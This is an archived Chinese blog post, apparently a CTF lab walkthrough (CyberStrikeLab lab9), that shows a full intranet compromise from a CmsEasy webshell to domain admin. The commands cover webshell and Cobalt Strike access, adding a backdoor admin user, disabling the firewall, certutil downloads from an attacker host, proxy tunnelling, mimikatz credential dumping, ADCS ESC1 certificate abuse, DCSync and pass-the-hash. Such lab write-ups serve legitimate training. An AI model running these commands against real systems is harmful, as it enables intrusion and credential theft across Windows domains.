---
title: cyber-lab9
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab9
published_at: '2026-01-17'
archived_at: '2027-01-01'
category: 02-redteam-intranet
tags:
- emo
summary: lab9 精简思路\n1 先在外网拿下shell，发现2个内网主机，88主机扫一下发现rdp登入，然后55主机利用ADCS-ESC1+DCync拿到域控hash，然后打hash传递 CmsEasy-任意文件读取漏洞 (cve-2021-42643)
  直接访问是一个cmseasy，访问/admin进入后台登入页面，adm...
license: 版权归原作者所有
content_hash: sha256:38533bf26fdd9519855b574b901084c382e83df4b3bb644f34a99369d29e7219
---

> **原文标题**：cyber-lab9
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab9>
> **发布日期**：2026-01-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab9

精简思路

```
先在外网拿下shell，发现2个内网主机，88主机扫一下发现rdp登入，然后55主机利用ADCS-ESC1+DCync拿到域控hash，然后打hash传递
```

## CmsEasy-任意文件读取漏洞 ([cve-2021-42643](https://jdr2021.github.io/2021/10/14/CmsEasy_7.7.5_20211012%e5%ad%98%e5%9c%a8%e4%bb%bb%e6%84%8f%e6%96%87%e4%bb%b6%e5%86%99%e5%85%a5%e5%92%8c%e4%bb%bb%e6%84%8f%e6%96%87%e4%bb%b6%e8%af%bb%e5%8f%96%e6%bc%8f%e6%b4%9e/#%e4%bb%bb%e6%84%8f%e6%96%87%e4%bb%b6%e5%86%99%e5%85%a5%e6%bc%8f%e6%b4%9egetshell))

直接访问是一个cmseasy，访问/admin进入后台登入页面，admin/admin123456登入

![image-20260117151050723](./images/01.webp)

这个easycms春秋云镜写过

<https://jdr2021.github.io/2021/10/14/CmsEasy_7.7.5_20211012%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%86%99%E5%85%A5%E5%92%8C%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/#%E5%AE%89%E8%A3%85%E5%8C%85%E4%B8%8B%E8%BD%BD>

![image-20260117152023797](./images/02.webp)

![image-20260117152149156](./images/03.webp)

然后写入马，蚁剑连接，根目录拿到flag

## PowerShell Payload上线cs

上传fscan，发现上传不完整？接下来2种打法，利用certutil.exe是上传fscan与stowaway，就不rpd登入了，第二种就是上线cs，然后提权到system然后rpd登入，然后再certutil.exe 上传。算了，锻炼一下，还是上线cs吧

```
sudo openvpn --config cyberstrikelab.com-lab9.ovpn --keepalive 10 60 --route-nopull --route 172.5.33.6 255.255.255.255 &
```

```
./teamserver 172.5.33.6 111111
```

![image-20260117154816875](./images/04.webp)

然后烂土豆提权

![image-20260117155045674](./images/05.webp)

然后添加用户呗

但是失败了？？？

```
shell REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f
shell net user hack Admin@123 /add
shell net localgroup Administrators hack /add
shell netsh firewall set opmode disable
```

那就只能远程下载了，kali起一个pyhton服务，远程下载文件

```
certutil.exe -urlcache -split -f http://172.16.233.2/win_agent.exe win_agent.exe
certutil.exe -urlcache -split -f http://172.16.233.2/fscan.exe fscan.exe
```

![image-20260117160111659](./images/06.webp)

```
10.6.6.55 DC
10.6.6.88 cyberweb
10.6.6.10 外网服务器
```

发现了一个证书类型的漏洞，在单独扫描cyberweb这台机器看看

![image-20260117160714858](./images/07.webp)

扫出一个其的rdp登入的用户密码，那就搭建代理登入呗（都可以在蚁剑完成，这里上线cs没啥必要）

```
./linux_x64_admin -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

然后rdp登入呗

```
proxychains4 xfreerdp /u:administrator /p:'qwe123!@#' /v:10.6.6.88 /cert:ignore /tls-seclevel:0 /drive:share,/mnt/xpw/kali_shard
```

C盘下得到flag2

![image-20260117162426391](./images/08.webp)

## ADCS-ESC1漏洞

然后上线cs，使用tcp正向连接的监听器生成stageless木马，然后还是是上面一样，还是利用跳板机与目标主机建立IPC$连接

```
shell net use \\10.6.6.88\C$ "qwe123!@#" /user:Administrator
```

上传后`stageless木马`管理员程序运行，然后再跳板机运行这

```
connect 10.6.6.88 4444
```

![image-20260117170346126](./images/09.webp)

然后猕猴桃抓哈希

```
shell C:\\Users\\Administrator\\Desktop\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords
" "exit"
```

![image-20260117180035663](./images/10.webp)

上传甜土豆提权看看CA名字-`cyberstrikelab-DC-CA`

![image-20260117183359363](./images/11.png)

然后配置hosts（但是这里我没配置也行）

```
10.6.6.55 cyberstrikelab.com
10.6.6.55 cyberstrikelab-DC-CA
10.6.6.55 DC.cyberstrikelab.com
```

利用 CYBERWEB$ 机器用户新建一个机器用户（在默认的 Active Directory 设置中，**任何经过认证的域用户**（包括普通的域用户 user，也包括机器账户 `CYBERWEB$`）都有权限在域内创建最多 **10 个**新的机器账户。这就是 `MachineAccountQuota`。而`Administrator` 是**本地管理员**。这个账号只管 10.6.6.88 这一台机器，出了这台机器，域控制器（DC）根本不认识它。为啥要创建用户再申请，因为不知道其**明文密码**是什么）

```
proxychains4 -q certipy account create -u CYBERWEB$ -hashes a8598db064328134344a5e59f5d2dc94 -dc-ip 10.6.6.55 -user citrus -dns DC.cyberstrikelab.com -debug
```

![image-20260117175836117](./images/12.webp)

使用创建好的机器账号申请一个证书（运行两次，第一次会报错）

```
proxychains4 -q certipy req -u 'citrus$@cyberstrikelab.com' -p 'CCg6zZYqGL2yN7VS' -ca 'cyberstrikelab-DC-CA' -target 10.6.6.55 -template 'Machine' -debug -dc-ip 10.6.6.55
```

![image-20260117180336256](./images/13.webp)

利用证书即可获取到域控机器账号的Hash

```
 proxychains4 -q certipy auth -pfx dc.pfx -dc-ip 10.6.6.55 -debug
```

报错Kali 机器时间和目标域控（DC）的时间相差太大了，那就伪造时间

```
faketime '2026-01-17 10:05:01' proxychains4 certipy -debug auth -pfx dc.pfx -dc-ip 10.6.6.55
```

![image-20260117180911557](./images/14.webp)

#### DCsync+PTH

利用域控机器的hash进行DCsync

```
proxychains -q impacket-secretsdump cyberstrikelab.com/dc\$@10.6.6.55 -hashes aad3b435b51404eeaad3b435b51404ee:2db140cbc5eb281248e332ae22ff314d
```

![image-20260117181654594](./images/15.webp)

```
proxychains4 impacket-smbexec -hashes :28cfbc91020438f2a064a63fff9871fa cyberstrikelab.com/Administrator@10.6.6.55
```

![image-20260117181433790](./images/16.webp)

```
这里ADCS-ESC1漏洞的打法简单点就是说利用证书伪造域控制器这台机器本身（dc）,然后利用DCsync（就是域控制器为了同步数据，可以拿到所有人的密hash）拿到域管理员的hash
```

但是看下面的文章，可以直接伪造域管理员

```
proxychains4 certipy req -u 'citrus$@cyberstrikelab.com' -p 'CCg6zZYqGL2yN7VS' -target 10.6.6.55 -dc-ip 10.6.6.55 -ca 'cyberstrikelab-DC-CA' -template 'DC' -upn 'administrator@cyberstrikelab.com'
```

[cyberstrikelab-Lab9靶机 WP-先知社区](https://xz.aliyun.com/news/18042)

[CyberStrikeLab-lab9-WP - 破防剑客 - 博客园](https://www.cnblogs.com/sec-geek/articles/19027692#%e8%bf%99%e4%b8%aa%e5%be%97%e7%94%a8system%e6%9d%83%e9%99%90%e4%bc%a0%e4%b8%aabadpotato%e5%b0%b1%e8%83%bd%e7%94%a8)

[cyberstrikelab-lab9](https://oceanzbz.cn/2025/05/26/%e6%94%bb%e9%98%b2%e6%b8%97%e9%80%8f/cyberstrikelab/lab9/#%e5%9c%9f%e8%b1%86%e6%8f%90%e6%9d%83)
